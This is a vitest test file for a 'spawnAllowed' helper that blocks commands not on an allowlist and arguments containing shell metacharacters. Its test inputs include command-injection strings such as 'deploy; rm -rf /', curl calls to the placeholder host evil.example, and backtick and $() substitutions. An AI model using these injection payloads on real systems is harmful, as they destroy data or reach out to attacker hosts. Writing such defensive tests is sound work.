import type { SpawnSyncOptions } from 'child_process'
import { describe, expect, it } from 'vitest'
import { spawnAllowed } from './safe-spawn.cjs'

type SpawnCall = { command: string; args: string[]; options: { shell?: boolean } }

function fakeSpawn() {
  const calls: SpawnCall[] = []
  const spawn = (command: string, args: readonly string[], options: SpawnSyncOptions) => {
    calls.push({
      command,
      args: [...args],
      options: { shell: options.shell === true },
    })
    return { status: 0 as number | null }
  }
  return { spawn, calls }
}

describe('spawnAllowed', () => {
  it('rejects commands that are not on the allowlist and does not spawn', () => {
    const { spawn, calls } = fakeSpawn()
    expect(() => spawnAllowed('bash', ['-c', 'echo ok'], {}, spawn)).toThrow(/Disallowed command/)
    expect(() => spawnAllowed('npx; curl evil.example', ['prisma'], {}, spawn)).toThrow(
      /Disallowed command/
    )
    expect(calls).toHaveLength(0)
  })

  it('rejects shell metacharacters in arguments and does not spawn', () => {
    const { spawn, calls } = fakeSpawn()
    const malicious = [
      ['prisma', 'migrate', 'deploy; rm -rf /'],
      ['next', 'start', '-H', '0.0.0.0 && curl evil.example'],
      ['next', 'start', '-p', '3000\ncurl evil.example'],
      ['@railway/cli', 'up', '--service', 'gulumen-webshop`id`'],
      ['prisma', '$(whoami)'],
    ]
    for (const args of malicious) {
      expect(() => spawnAllowed('npx', args, { stdio: 'inherit', shell: true }, spawn)).toThrow(
        /metacharacters/
      )
    }
    expect(calls).toHaveLength(0)
  })

  it('spawns allowlisted npx with an argument array and shell disabled', () => {
    const { spawn, calls } = fakeSpawn()
    const result = spawnAllowed(
      'npx',
      ['prisma', 'migrate', 'deploy'],
      { stdio: 'inherit', shell: true },
      spawn
    )
    expect(result).toEqual({ status: 0 })
    expect(calls).toHaveLength(1)
    expect(calls[0].options.shell).toBe(false)
    expect(calls[0].args.slice(-3)).toEqual(['prisma', 'migrate', 'deploy'])
    expect(calls[0].command === process.execPath || calls[0].command === 'npx').toBe(true)
    expect(calls[0].args.join(' ')).not.toMatch(/[|&;<>`$]/)
  })
})
